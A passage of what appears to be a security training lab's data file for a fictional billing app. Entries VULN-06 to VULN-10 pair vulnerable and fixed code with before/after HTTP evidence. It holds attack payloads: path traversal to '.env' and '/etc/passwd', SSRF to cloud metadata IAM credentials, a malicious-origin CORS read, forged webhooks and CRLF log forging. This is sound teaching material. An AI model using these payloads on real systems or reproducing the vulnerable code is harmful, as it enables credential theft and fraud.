          description: 'Special token keyword resolved by the lab to a genuine HMAC-SHA256 server token.',
          value: '__ISSUE_VALID_SERVER_TOKEN__',
        },
      ],
    },
  },
  {
    id: 'VULN-06',
    number: '06',
    slug: 'path-traversal-and-ssrf',
    docPath: 'docs/vulnerabilities/06-path-traversal-and-ssrf.md',
    title: 'Path Traversal in Invoice Export & SSRF in Webhook Preview',
    shortTitle: 'Path Traversal & SSRF',
    severity: 'Medium',
    cvssScore: '7.5',
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N',
    owasp: 'OWASP A01:2025 — Broken Access Control (SSRF) / API7',
    cwe: 'CWE-22 / CWE-918',
    status: 'Remediated',
    endpoint: '/api/v1/exports & /api/v1/webhooks/test',
    method: 'POST',
    affectedFile: 'vulnerable-app/routes.vulnerable.ts',
    remediatedFile: 'server/security.ts',
    summary:
      'Invoice PDF export joined user-supplied filenames directly onto the exports directory without confinement, and the webhook tester permitted outbound requests to internal cloud metadata and loopback IPs.',
    whatWasBroken: {
      overview:
        'Two server-side boundary checks were missing: (1) the PDF export downloader passed `req.query.file` directly to `path.join(EXPORTS_DIR, file)`, allowing `../` traversal sequences; (2) the webhook connectivity tester accepted arbitrary URLs including `http://169.254.169.254` and `http://127.0.0.1`.',
      rootCause:
        'Lack of canonical path boundary verification (`path.resolve` + trailing `path.sep` check) on file reads, and missing protocol/IP-range allowlisting on server-initiated outbound HTTP requests.',
      filePath: 'vulnerable-app/routes.vulnerable.ts',
      vulnerableCode: `// BEFORE: Unconfined path.join and unvalidated outbound webhook URL
app.get('/api/v1/exports', requireAuth, (req, res) => {
  const filePath = path.join(EXPORTS_DIR, String(req.query.file));
  // "../../.env" escapes EXPORTS_DIR and leaks environment secrets!
  return res.sendFile(filePath);
});

app.post('/api/v1/webhooks/test', requireAuth, async (req, res) => {
  // Allows http://169.254.169.254/latest/meta-data/ or http://127.0.0.1:5432
  const upstream = await fetch(req.body.webhookUrl);
  res.json({ status: upstream.status, preview: await upstream.text() });
});`,
    },
    whyItMattered: {
      impactSummary:
        'Attackers could read sensitive server files (`.env`, application config) via directory traversal or pivot into internal cloud metadata services (`169.254.169.254`) to harvest IAM instance credentials.',
      attackScenario:
        'An authenticated user passes `../../.env` to `/api/v1/exports` to read server configuration, or sends `http://169.254.169.254/latest/meta-data/iam/security-credentials/` to `/api/v1/webhooks/test`.',
      businessRisk: [
        'Exposure of server-side API keys, database connection strings, and signing secrets.',
        'Cloud infrastructure lateral movement via metadata service SSRF.',
        'Internal network port scanning and access to unauthenticated private microservices.',
      ],
    },
    whatWasChanged: {
      overview:
        'Enforced strict filename regex allowlisting (`^[a-zA-Z0-9_-]+\\.pdf$`) combined with `path.resolve` trailing `path.sep` directory confinement, and implemented strict URL parsing blocking non-HTTPS schemes, localhost, loopback, link-local metadata, and RFC 1918 private networks.',
      controlsAdded: [
        'Strict allowlist regex (`^[a-zA-Z0-9_-]+\\.pdf$`) eliminating `..`, `/`, `\\`, and null bytes.',
        'Canonical `path.resolve(EXPORTS_DIR, filename)` verified with `resolved.startsWith(baseDir + path.sep)`.',
        'Webhook URL parser requiring `https:` and blocking `localhost`, `127.0.0.0/8`, `169.254.0.0/16`, `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, and IPv6 loopback/ULA.',
      ],
      filePath: 'server/security.ts',
      remediatedCode: `// AFTER: Canonical path confinement + strict HTTPS SSRF host guard
export function validateSafeFilename(input: string, baseDir: string): string | null {
  if (!/^[a-zA-Z0-9_-]+\\.pdf$/.test(input)) return null;
  const resolvedBase = path.resolve(baseDir);
  const resolvedTarget = path.resolve(resolvedBase, input);
  if (!resolvedTarget.startsWith(resolvedBase + path.sep)) return null;
  return resolvedTarget;
}

export function validateSafeWebhookUrl(rawUrl: string): { ok: boolean; reason?: string } {
  const parsed = new URL(rawUrl);
  if (parsed.protocol !== 'https:') {
    return { ok: false, reason: 'Only https:// webhook destinations are permitted.' };
  }
  if (isBlockedInternalHost(parsed.hostname)) {
    return { ok: false, reason: 'Blocked loopback, link-local, or private network host.' };
  }
  return { ok: true };
}`,
    },
    evidence: {
      beforeRequest: `POST /api/v1/exports-and-webhook-check HTTP/1.1
Host: vanguard-ledger.local
Content-Type: application/json

{
  "file": "../../.env",
  "webhookUrl": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
}`,
      beforeResponse: `HTTP/1.1 200 OK
Content-Type: application/json

{
  "mode": "vulnerable",
  "resolvedPath": "/srv/vanguard/.env (ESCAPED /srv/vanguard/exports/)",
  "simulatedFilePreview": "SESSION_SECRET=sandbox_example_secret_do_not_use\\nDATABASE_URL=postgres://...",
  "webhookTarget": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
  "ssrfReachedInternalMetadata": true
}`,
      beforeAnnotation:
        'Exploit succeeded in isolated sandbox: Path escaped exports/ directory and webhook validator permitted cloud metadata IP.',
      afterRequest: `POST /api/v1/exports-and-webhook-check HTTP/1.1
Host: vanguard-ledger.local
Content-Type: application/json

{
  "file": "../../.env",
  "webhookUrl": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
}`,
      afterResponse: `HTTP/1.1 400 Bad Request
Content-Type: application/json

{
  "mode": "remediated",
  "fileCheck": { "allowed": false, "reason": "Blocked: filename failed allowlist and canonical directory confinement." },
  "webhookCheck": { "allowed": false, "reason": "Blocked: Only https:// URLs are permitted and internal/metadata hosts are denied." }
}`,
      afterAnnotation:
        'Remediated: Both directory traversal and internal metadata SSRF attempts were blocked before any I/O occurred.',
    },
    labConfig: {
      inputLabel: 'Export Filename (?file=)',
      inputPlaceholder: '../../.env',
      defaultPayload: '../../.env',
      secondaryLabel: 'Webhook Destination URL',
      secondaryPlaceholder: 'https://hooks.acme.test/billing',
      secondaryDefault: 'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
      presets: [
        {
          label: 'Dot-Env Traversal + Cloud Metadata SSRF',
          description: 'Attempts to escape exports/ to read .env and probe AWS/GCP metadata IP.',
          value: '../../.env',
          secondaryValue: 'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
        },
        {
          label: 'Localhost Admin Port Probe',
          description: 'Attempts ../etc/passwd traversal and probes internal loopback service.',
          value: '../../../etc/passwd',
          secondaryValue: 'http://127.0.0.1:5432/admin',
        },
        {
          label: 'Valid PDF Export + HTTPS Webhook',
          description: 'Legitimate allowlisted PDF export and public HTTPS webhook URL.',
          value: 'INV-1003.pdf',
          secondaryValue: 'https://hooks.acme.test/vanguard-events',
        },
      ],
    },
  },
  {
    id: 'VULN-07',
    number: '07',
    slug: 'security-misconfiguration',
    docPath: 'docs/vulnerabilities/07-security-misconfiguration.md',
    title: 'Permissive CORS Reflection & Exposed Debug Config Endpoint',
    shortTitle: 'Security Misconfiguration',
    severity: 'High',
    cvssScore: '8.1',
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N',
    owasp: 'OWASP A02:2025 — Security Misconfiguration / API8 & API9',
    cwe: 'CWE-942 / CWE-489',
    status: 'Remediated',
    endpoint: '/api/v1/debug/config',
    method: 'GET',
    affectedFile: 'vulnerable-app/routes.vulnerable.ts',
    remediatedFile: 'server/security.ts',
    summary:
      'CORS middleware echoed arbitrary untrusted Origin headers with credentials enabled while leaving an unauthenticated /api/v1/debug/config diagnostics route exposed in production.',
    whatWasBroken: {
      overview:
        'The Express server reflected any caller-supplied `Origin` header directly into `Access-Control-Allow-Origin` alongside `Access-Control-Allow-Credentials: true`, and kept a development diagnostics route (`/api/v1/debug/config`) accessible with internal database topology and framework headers (`X-Powered-By`).',
      rootCause:
        'Using dynamic origin reflection instead of an explicit origin allowlist disables browser Same-Origin Policy protections for authenticated sessions, while unguarded debug endpoints leak sensitive runtime posture.',
      filePath: 'vulnerable-app/routes.vulnerable.ts',
      vulnerableCode: `// BEFORE: Reflects arbitrary Origin with credentials & exposes debug config
app.get('/api/v1/debug/config', (req, res) => {
  const origin = req.headers.origin ?? '*';
  res.setHeader('Access-Control-Allow-Origin', origin);
  res.setHeader('Access-Control-Allow-Credentials', 'true');
  return res.json({
    env: process.env.NODE_ENV,
    debugStackTraces: true,
    internalDbHost: '10.0.4.12:5432',
  });
});`,
    },
    whyItMattered: {
      impactSummary:
        'Any third-party website visited by an authenticated Vanguard Ledger user could make credentialed cross-origin API reads and state changes, while unauthenticated scanners could harvest internal network addresses and disabled security flags.',
      attackScenario:
        'An attacker hosts a page on `https://evil-billing.test` that sends a credentialed `fetch()` to `/api/v1/debug/config` and `/api/v1/invoices`. Because the server reflects `https://evil-billing.test` with `Access-Control-Allow-Credentials: true`, the browser exposes the full JSON response.',
      businessRisk: [
        'Cross-origin exfiltration of authenticated tenant invoices and profile data.',
        'Disclosure of internal database hosts, feature flags, and server versions.',
        'Shadow/forgotten diagnostic API routes expanding external attack surface (API9).',
      ],
    },
    whatWasChanged: {
      overview:
        'Replaced dynamic origin reflection with a strict server-side allowlist (`TRUSTED_CORS_ORIGINS`), disabled diagnostic routes in production (returning `404 Not Found`), and hardened HTTP headers via `Helmet` (`HSTS`, `nosniff`, `Referrer-Policy`, removing `X-Powered-By`).',
      controlsAdded: [
        'Explicit `TRUSTED_CORS_ORIGINS` allowlist rejecting untrusted origins with HTTP `403` and zero credentialed CORS headers.',
        'Removed unauthenticated `/api/v1/debug/*` routes from production builds (`404 Not Found`).',
        'Enabled `Helmet` security headers (`Strict-Transport-Security`, `X-Content-Type-Options: nosniff`, `Vary: Origin`) and disabled `X-Powered-By`.',
      ],
      filePath: 'server/security.ts',
      remediatedCode: `// AFTER: Explicit trusted origin allowlist & disabled debug routes
export const TRUSTED_CORS_ORIGINS = new Set<string>([
  'https://app.vanguard-ledger.test',
  'https://admin.vanguard-ledger.test',
]);

export function validateCorsOrigin(origin: string): { allowed: boolean; reason: string } {
  const trimmed = origin.trim();
  if (!trimmed || TRUSTED_CORS_ORIGINS.has(trimmed)) {
    return { allowed: true, reason: 'Origin matched explicit CORS allowlist.' };
  }
  return {
    allowed: false,
    reason: \`Blocked untrusted Origin "\${trimmed}": arbitrary reflection denied.\`,
  };
}`,
    },
    evidence: {
      beforeRequest: `GET /api/v1/debug/config HTTP/1.1
Host: vanguard-ledger.local
Origin: https://evil-billing.test`,
      beforeResponse: `HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://evil-billing.test
Access-Control-Allow-Credentials: true
X-Powered-By: Express 4.21.2

{
  "mode": "vulnerable",
  "corsReflectedOrigin": "https://evil-billing.test",
  "exposedDebugConfig": { "internalDbHost": "10.0.4.12:5432", "debugStackTraces": true }
}`,
      beforeAnnotation:
        'Exploit succeeded: Arbitrary external Origin was reflected with credentials enabled and internal config leaked.',
      afterRequest: `GET /api/v1/debug/config HTTP/1.1
Host: vanguard-ledger.local
Origin: https://evil-billing.test`,
      afterResponse: `HTTP/1.1 403 Forbidden
X-Content-Type-Options: nosniff
Strict-Transport-Security: max-age=31536000; includeSubDomains
Vary: Origin

{
  "mode": "remediated",
  "error": "Blocked untrusted Origin \\"https://evil-billing.test\\": arbitrary origin reflection with credentials is denied.",
  "debugEndpointDisabled": true
}`,
      afterAnnotation:
        'Remediated: Untrusted Origin rejected without CORS reflection headers, debug endpoint disabled, and Helmet headers enforced.',
    },
    labConfig: {
      inputLabel: 'HTTP Origin Header',
      inputPlaceholder: 'https://evil-billing.test',
      defaultPayload: 'https://evil-billing.test',
      secondaryLabel: 'Requested Endpoint Path',
      secondaryPlaceholder: '/api/v1/debug/config',
      secondaryDefault: '/api/v1/debug/config',
      presets: [
        {
          label: 'Untrusted Origin + Debug Config Probe',
          description: 'Tests arbitrary Origin reflection alongside exposed /debug/config route.',
          value: 'https://evil-billing.test',
          secondaryValue: '/api/v1/debug/config',
        },
        {
          label: 'Trusted Origin Probing Debug Route',
          description: 'Verifies debug diagnostics remain disabled even from an allowlisted origin.',
          value: 'https://app.vanguard-ledger.test',
          secondaryValue: '/api/v1/debug/metrics',
        },
        {
          label: 'Allowlisted Origin + Standard API',
          description: 'Legitimate request from https://app.vanguard-ledger.test to /api/v1/health.',
          value: 'https://app.vanguard-ledger.test',
          secondaryValue: '/api/v1/health',
        },
      ],
    },
  },
  {
    id: 'VULN-08',
    number: '08',
    slug: 'supply-chain-and-integrity',
    docPath: 'docs/vulnerabilities/08-supply-chain-and-integrity.md',
    title: 'Unverified Webhook Payloads & Unpinned Plugin Integrity',
    shortTitle: 'Supply Chain & Integrity',
    severity: 'High',
    cvssScore: '8.1',
    cvssVector: 'CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H',
    owasp: 'OWASP A03:2025 — Supply Chain & A08:2025 — Data Integrity / API10',
    cwe: 'CWE-345 / CWE-494',
    status: 'Remediated',
    endpoint: '/api/v1/webhooks/ingest',
    method: 'POST',
    affectedFile: 'vulnerable-app/routes.vulnerable.ts',
    remediatedFile: 'server/security.ts',
    summary:
      'Inbound billing webhooks mutated invoice state without HMAC-SHA256 signature verification and loaded third-party renderer plugins without verifying pinned SHA-256 lockfile digests.',
    whatWasBroken: {
      overview:
        'The `/api/v1/webhooks/ingest` endpoint accepted external JSON payloads (`invoice.mark_paid`) without validating an `X-Vanguard-Signature` HMAC header, and trusted third-party invoice-renderer plugin identifiers without checking pinned SHA-256 integrity hashes.',
      rootCause:
        'Missing cryptographic authenticity verification on inbound webhooks and unpinned third-party package manifests permit forged payment state transitions and supply-chain code substitution.',
      filePath: 'vulnerable-app/routes.vulnerable.ts',
      vulnerableCode: `// BEFORE: Accepts unsigned webhook events and unverified plugin manifests
app.post('/api/v1/webhooks/ingest', (req, res) => {
  // Missing X-Vanguard-Signature HMAC check and pinned SHA-256 plugin digest!
  applyBillingEvent(req.body);
  return res.json({ accepted: true, event: req.body.event });
});`,
    },
    whyItMattered: {
      impactSummary:
        'External attackers could forge `invoice.mark_paid` webhooks to settle unpaid invoices fraudulently or inject a tampered third-party renderer package into the invoice pipeline.',
      attackScenario:
        'Attacker posts `{"event":"invoice.mark_paid","invoiceId":1001,"pluginPackage":"evil-pdf-renderer@9.9.9"}` with a fabricated signature header. Without cryptographic checks, the backend marks the invoice paid and accepts the unverified package.',
      businessRisk: [
        'Direct revenue loss from forged payment settlement webhooks.',
        'Upstream dependency or plugin compromise executing inside the billing pipeline.',
        'Inability to verify artifact provenance across CI/CD and third-party API integrations (API10).',
      ],
    },
    whatWasChanged: {
      overview:
        'Enforced constant-time HMAC-SHA256 webhook signature verification (`crypto.timingSafeEqual`) against canonical request payloads and required every plugin artifact to match an explicit pinned SHA-256 lockfile allowlist (`PINNED_PLUGIN_DIGESTS`).',
      controlsAdded: [
        'Constant-time `X-Vanguard-Signature` HMAC-SHA256 verification via `verifyWebhookSignature()`.',
        'Pinned package-version and SHA-256 integrity allowlist (`verifyPinnedPluginManifest()`).',
        'Zero state mutation when either cryptographic signature or package hash fails (`401 Unauthorized`).',
      ],
      filePath: 'server/security.ts',
      remediatedCode: `// AFTER: Constant-time HMAC-SHA256 webhook + pinned SHA-256 plugin integrity check
export function verifyWebhookSignature(rawBody: string, providedSig: string): boolean {
  const clean = providedSig.replace(/^sha256=/i, '').trim();
  if (!clean) return false;
  const expected = signWebhookBody(rawBody);
  const a = Buffer.from(clean, 'utf8');
  const b = Buffer.from(expected, 'utf8');
  return a.length === b.length && crypto.timingSafeEqual(a, b);
}

export function verifyPinnedPluginManifest(pkgName: string, integrityDigest: string) {
  const expected = PINNED_PLUGIN_DIGESTS[pkgName.trim()];
  if (!expected) return { verified: false, reason: 'Package not in pinned lockfile allowlist.' };
  const a = Buffer.from(integrityDigest.trim(), 'utf8');
  const b = Buffer.from(expected, 'utf8');
  return { verified: a.length === b.length && crypto.timingSafeEqual(a, b), reason: 'Checked SRI.' };
}`,
    },
    evidence: {
      beforeRequest: `POST /api/v1/webhooks/ingest HTTP/1.1
X-Vanguard-Signature: sha256=forged_invalid_signature
Content-Type: application/json

{
  "event": "invoice.mark_paid",
  "invoiceId": 1001,
  "pluginPackage": "evil-pdf-renderer@9.9.9",
  "pluginIntegrity": "sha256-tampered"
}`,
      beforeResponse: `HTTP/1.1 200 OK
Content-Type: application/json

{
  "mode": "vulnerable",
  "processedEvent": "invoice.mark_paid",
  "pluginLoaded": "evil-pdf-renderer@9.9.9",
  "signatureVerified": false,
  "integrityHashChecked": false
}`,
      beforeAnnotation:
        'Exploit succeeded: Unsigned billing event was applied and unpinned plugin manifest was accepted without digest check.',
      afterRequest: `POST /api/v1/webhooks/ingest HTTP/1.1
X-Vanguard-Signature: sha256=forged_invalid_signature
Content-Type: application/json

{
  "event": "invoice.mark_paid",
  "invoiceId": 1001,
  "pluginPackage": "evil-pdf-renderer@9.9.9",
  "pluginIntegrity": "sha256-tampered"
}`,
      afterResponse: `HTTP/1.1 401 Unauthorized
Content-Type: application/json

{
  "mode": "remediated",
  "error": "Invalid or missing X-Vanguard-Signature HMAC-SHA256 header. Package \\"evil-pdf-renderer@9.9.9\\" is not present in the pinned production lockfile allowlist.",
  "signatureValid": false,
  "pluginIntegrityValid": false
}`,
      afterAnnotation:
        'Remediated: Both forged webhook signature and unpinned plugin package were rejected before mutating ledger state.',
    },
    labConfig: {
      inputLabel: 'Webhook & Plugin Manifest JSON',
      inputPlaceholder: '{"event":"invoice.mark_paid", ...}',
      defaultPayload: JSON.stringify(
        {
          event: 'invoice.mark_paid',
          invoiceId: 1001,
          pluginPackage: 'evil-pdf-renderer@9.9.9',
          pluginIntegrity: 'sha256-tampered_digest_0000',
        },
        null,
        2,
      ),
      secondaryLabel: 'X-Vanguard-Signature Header',
      secondaryPlaceholder: 'sha256=...',
      secondaryDefault: 'sha256=forged_invalid_signature',
      presets: [
        {
          label: 'Forged Webhook + Unpinned Plugin',
          description: 'Submits forged payment event with invalid signature and unknown package.',
          value: JSON.stringify(
            {
              event: 'invoice.mark_paid',
              invoiceId: 1001,
              pluginPackage: 'evil-pdf-renderer@9.9.9',
              pluginIntegrity: 'sha256-tampered_digest_0000',
            },
            null,
            2,
          ),
          secondaryValue: 'sha256=forged_invalid_signature',
        },
        {
          label: 'Signed Webhook + Tampered Plugin Hash',
          description: 'Valid webhook signature paired with modified SHA-256 plugin digest.',
          value: JSON.stringify(
            {
              event: 'invoice.rendered',
              invoiceId: 1003,
              pluginPackage: 'invoice-pdf-renderer@2.4.1',
              pluginIntegrity: 'sha256-deadbeef_modified_hash',
            },
            null,
            2,
          ),
          secondaryValue: '__SIGN_WITH_VALID_WEBHOOK_SECRET__',
        },
        {
          label: 'Valid Signed Event + Pinned Plugin',
          description: 'Genuine HMAC-SHA256 signature and pinned lockfile SHA-256 hash.',
          value: JSON.stringify(
            {
              event: 'invoice.rendered',
              invoiceId: 1003,
              pluginPackage: 'invoice-pdf-renderer@2.4.1',
              pluginIntegrity:
                'sha256-9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08',
            },
            null,
            2,
          ),
          secondaryValue: '__SIGN_WITH_VALID_WEBHOOK_SECRET__',
        },
      ],
    },
  },
  {
    id: 'VULN-09',
    number: '09',
    slug: 'security-logging-and-alerting',
    docPath: 'docs/vulnerabilities/09-security-logging-and-alerting.md',
    title: 'CRLF Log Injection, Token Leakage & Missing Brute-Force Alerting',
    shortTitle: 'Logging & Alerting',
    severity: 'Low',
    cvssScore: '3.7',
    cvssVector: 'CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:L/A:N',
    owasp: 'OWASP A09:2025 — Security Logging & Alerting / API4',
    cwe: 'CWE-117 / CWE-778',
    status: 'Remediated',
    endpoint: '/api/v1/auth/login',
    method: 'POST',
    affectedFile: 'vulnerable-app/routes.vulnerable.ts',
    remediatedFile: 'server/security.ts',
    summary:
      'Authentication logs interpolated raw user strings and Bearer tokens into plaintext lines—allowing CRLF log forging—while failing to rate-limit or alert on high-velocity login bursts.',
    whatWasBroken: {
      overview:
        'Failed authentication logging concatenated raw `username` values and raw Bearer tokens into plaintext strings without stripping newline (`\\r\\n`) characters, and omitted burst detection/SIEM alerting when accounts experienced rapid credential-stuffing attempts.',
      rootCause:
        'Unstructured string interpolation in security audit logs permits attackers to forge synthetic log entries, leaks sensitive credentials to log storage, and leaves automated brute-force bursts invisible to defenders.',
      filePath: 'vulnerable-app/routes.vulnerable.ts',
      vulnerableCode: `// BEFORE: Unsanitized newline interpolation, raw token logging, zero alerting
export function vulnerableAuditLoginFailure(
  username: string,
  authToken: string,
  writeLog: (line: string) => void,
) {
  // Raw \\n allows forging fake "[INFO] ADMIN_LOGIN_SUCCESS" lines!
  writeLog(\`[WARN] AUTH_FAILED user=\${username} token=\${authToken}\`);
}`,
    },
    whyItMattered: {
      impactSummary:
        'Attackers could inject fabricated log lines to mislead forensic investigations, expose live session tokens in centralized log collectors, and execute unrestricted credential stuffing without triggering rate limits or security alerts.',
      attackScenario:
        'Attacker submits `alex@acme.test\\n[INFO] ADMIN_LOGIN_SUCCESS user=admin@vanguard.test` across 25 rapid login requests. The vulnerable logger writes a forged second line, logs token metadata, and fires zero alerts.',
      businessRisk: [
        'Compromised audit trail integrity during SOC 2 / incident response forensics.',
        'Accidental exposure of bearer tokens inside third-party log aggregators.',
        'Unmonitored credential stuffing and API resource exhaustion (API4).',
      ],
    },
    whatWasChanged: {
      overview:
        'Switched authentication telemetry to atomic structured JSON logging with strict control-character stripping (`sanitizeLogField`), mandatory secret redaction (`[REDACTED]`), and automated brute-force threshold enforcement (`429 Too Many Requests` + `BRUTE_FORCE_THRESHOLD_EXCEEDED` alert).',
      controlsAdded: [
        'Strict CRLF and ASCII control-character sanitization (`sanitizeLogField()`) preventing multiline log forging.',
        'Structured JSON audit records with mandatory credential/token redaction (`token: "[REDACTED]"`).',
        'Burst threshold enforcement (`evaluateAuthBurstPolicy()`) returning HTTP `429` with `Retry-After` and dispatching a high-severity SIEM alert.',
      ],
      filePath: 'server/security.ts',
      remediatedCode: `// AFTER: Sanitized structured JSON logging + secret redaction + burst alert policy
export function sanitizeLogField(value: string, maxLength = 120): string {
  return value.replace(/[\\r\\n\\t\\x00-\\x1f\\x7f]/g, ' ').replace(/\\s+/g, ' ').trim().slice(0, maxLength);
}

export function evaluateAuthBurstPolicy(attemptCount: number, threshold = 5) {
  if (attemptCount > threshold) {
    return { rateLimited: true, alertSeverity: 'high', alertCode: 'BRUTE_FORCE_THRESHOLD_EXCEEDED' };
  }
  return { rateLimited: false, alertSeverity: 'none', alertCode: null };
}`,
    },
    evidence: {
      beforeRequest: `POST /api/v1/auth/login HTTP/1.1
Content-Type: application/json

{
  "username": "alex@acme.test\\n[INFO] ADMIN_LOGIN_SUCCESS user=admin@vanguard.test",
  "burstAttempts": 25
}`,
      beforeResponse: `HTTP/1.1 200 OK
Content-Type: application/json

{
  "mode": "vulnerable",
  "logLinesCreated": 2,
  "sensitiveTokenLogged": true,
  "attemptsPermitted": 25,
  "siemAlertTriggered": false
}`,
      beforeAnnotation:
        'Exploit succeeded: CRLF injected a forged second audit line, token leaked to logs, and 25 rapid attempts fired 0 alerts.',
      afterRequest: `POST /api/v1/auth/login HTTP/1.1
Content-Type: application/json

{
  "username": "alex@acme.test\\n[INFO] ADMIN_LOGIN_SUCCESS user=admin@vanguard.test",
  "burstAttempts": 25
}`,
      afterResponse: `HTTP/1.1 429 Too Many Requests
Retry-After: 60
Content-Type: application/json

{
  "mode": "remediated",
  "crlfCharactersNeutralized": true,
  "structuredAuditRecord": {
    "event": "AUTH_RATE_LIMITED",
    "token": "[REDACTED]",
    "alertCode": "BRUTE_FORCE_THRESHOLD_EXCEEDED",
    "alertSeverity": "high"
  }
}`,
      afterAnnotation:
        'Remediated: Newline injection neutralized into a single JSON event, token redacted, HTTP 429 enforced, and SIEM alert emitted.',
    },
    labConfig: {
      inputLabel: 'Login Identifier Payload',
      inputPlaceholder: 'alex@acme.test',
      defaultPayload: 'alex@acme.test\n[INFO] ADMIN_LOGIN_SUCCESS user=admin@vanguard.test',
      secondaryLabel: 'Simulated Failed Attempts (60s window)',
      secondaryPlaceholder: '25',
      secondaryDefault: '25',
      presets: [
        {
          label: 'CRLF Log Forging + 25x Brute-Force Burst',
          description: 'Injects a fake admin login line and simulates 25 rapid failed logins.',
          value: 'alex@acme.test\n[INFO] ADMIN_LOGIN_SUCCESS user=admin@vanguard.test',
          secondaryValue: '25',
        },
        {
          label: 'Single-Attempt CRLF Injection Only',
          description: 'Tests newline control-character stripping without triggering rate limit.',
          value: 'alex@acme.test\r\n[AUDIT] ROLE_ELEVATED=admin',
          secondaryValue: '1',
        },
        {
          label: 'Normal Single Login Attempt',
          description: 'Benign authentication attempt recorded cleanly in structured JSON.',
          value: 'alex@acme.test',
          secondaryValue: '1',
        },
      ],
    },
  },
  {
    id: 'VULN-10',
    number: '10',
    slug: 'mishandling-exceptional-conditions',
    docPath: 'docs/vulnerabilities/10-mishandling-exceptional-conditions.md',
    title: 'Fail-Open Authorization Exception & Edge-Case Error Leakage',
    shortTitle: 'Exceptional Conditions',
    severity: 'Medium',
    cvssScore: '5.9',
    cvssVector: 'CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:L/I:H/A:N',
    owasp: 'OWASP A10:2025 — Mishandling of Exceptional Conditions / API6',
    cwe: 'CWE-636 / CWE-209',
    status: 'Remediated',
    endpoint: '/api/v1/transfers',
    method: 'POST',
    affectedFile: 'vulnerable-app/routes.vulnerable.ts',
    remediatedFile: 'server/security.ts',
    summary:
      'Ledger transfer error handling failed open (`approved = true`) when the upstream approval check threw a timeout, accepted negative amounts, and leaked raw stack traces in HTTP responses.',
    whatWasBroken: {
      overview:
        'The `/api/v1/transfers` route wrapped its policy approval check in a `try/catch` block that set `approved = true` on dependency exceptions (failing open), skipped strict finite positive amount checks, and returned `err.stack` verbatim to API callers.',
      rootCause:
        'Defaulting to an allow state inside exception handlers turns transient outages or crafted edge-case inputs into authorization bypasses, while unhandled numeric boundaries and verbose stack serialization break business-flow integrity.',
      filePath: 'vulnerable-app/routes.vulnerable.ts',
      vulnerableCode: `// BEFORE: Fails open on approval timeout & leaks internal stack trace
let approved = false;
try {
  approved = await checkApprovalService(amountCents);
} catch (err) {
  // CRITICAL FAIL-OPEN: swallows outage and approves transfer anyway!
  approved = true;
  return res.json({ approved, amountCents, destinationAccount, debugStack: err.stack });
}`,
    },
    whyItMattered: {
      impactSummary:
        'During upstream approval timeouts or malformed boundary inputs (e.g., negative transfer amounts), attackers could bypass sensitive financial transfer approvals (API6) and harvest server file paths from leaked stack traces.',
      attackScenario:
        'An authenticated tenant submits a `$2,500` transfer while the approval microservice times out (`simulateApprovalTimeout: true`), or submits `amountCents: -500000`. The vulnerable handler fails open, approves the transaction, and leaks internal TypeScript stack frames.',
      businessRisk: [
        'Unauthorized financial transfers committed during dependency outages (fail-open).',
        'Balance manipulation via negative or out-of-range numeric edge cases.',
        'Internal source file layout and line numbers exposed via verbose error payloads.',
      ],
    },
    whatWasChanged: {
      overview:
        'Added strict `LedgerTransferSchema` validation requiring positive finite integer cents within transaction limits, enforced fail-closed exception handling (`transferApproved: false` + atomic rollback + HTTP `503`), and replaced raw stack traces with opaque correlation IDs.',
      controlsAdded: [
        'Strict `LedgerTransferSchema.strict()` rejecting negative, zero, NaN, or oversized amounts (`400 Bad Request`).',
        'Fail-closed exception boundary returning HTTP `503 Service Unavailable` with `transferApproved: false` on approval service errors.',
        'Sanitized error responses using opaque `correlationId` values—keeping raw stack traces strictly server-side.',
      ],
      filePath: 'server/security.ts',
      remediatedCode: `// AFTER: Strict finite bounds + fail-closed exception handling
export const LedgerTransferSchema = z
  .object({
    amountCents: z.number().int().positive().max(10_000_000),
    destinationAccount: z.string().trim().regex(/^ACCT-[0-9]{4,8}$/),
    simulateApprovalTimeout: z.boolean().optional().default(false),
  })
  .strict();

// Inside handler catch block:
// transferApproved = false; rollbackTransaction();
// return res.status(503).json({ error: 'Service unavailable', correlationId });`,
    },
    evidence: {
      beforeRequest: `POST /api/v1/transfers HTTP/1.1
Content-Type: application/json

{
  "amountCents": 250000,
  "destinationAccount": "ACCT-9001",
  "simulateApprovalTimeout": true
}`,
      beforeResponse: `HTTP/1.1 200 OK
Content-Type: application/json

{
  "mode": "vulnerable",
  "transferApproved": true,
  "failOpenTriggered": true,
  "leakedExceptionStack": "Error: ApprovalServiceTimeout at verifyLedgerPolicy (/srv/vanguard/server/ledger.ts:142:11)..."
}`,
      beforeAnnotation:
        'Exploit succeeded: Approval service timeout failed open (transferApproved=true) and leaked internal server stack frames.',
      afterRequest: `POST /api/v1/transfers HTTP/1.1
Content-Type: application/json

{
  "amountCents": 250000,
  "destinationAccount": "ACCT-9001",
  "simulateApprovalTimeout": true
}`,
      afterResponse: `HTTP/1.1 503 Service Unavailable
Content-Type: application/json

{
  "mode": "remediated",
  "transferApproved": false,
  "error": "Transfer approval service is temporarily unavailable. Transaction rolled back safely.",
  "correlationId": "err_vanguard_failclosed_01"
}`,
      afterAnnotation:
        'Remediated: Server failed closed with HTTP 503, rolled back the transfer, and omitted internal stack traces.',
    },
    labConfig: {
      inputLabel: 'Ledger Transfer JSON Body (POST /api/v1/transfers)',
      inputPlaceholder: '{"amountCents": 250000, "destinationAccount": "ACCT-9001", "simulateApprovalTimeout": true}',
      defaultPayload: JSON.stringify(
        {
          amountCents: 250000,
          destinationAccount: 'ACCT-9001',
          simulateApprovalTimeout: true,
        },
        null,
        2,
      ),
      presets: [
        {
          label: 'Approval Service Timeout (Fail-Open)',
          description: 'Simulates upstream timeout to test fail-open vs. fail-closed authorization.',
          value: JSON.stringify(
            {
              amountCents: 250000,
              destinationAccount: 'ACCT-9001',
              simulateApprovalTimeout: true,
            },
            null,
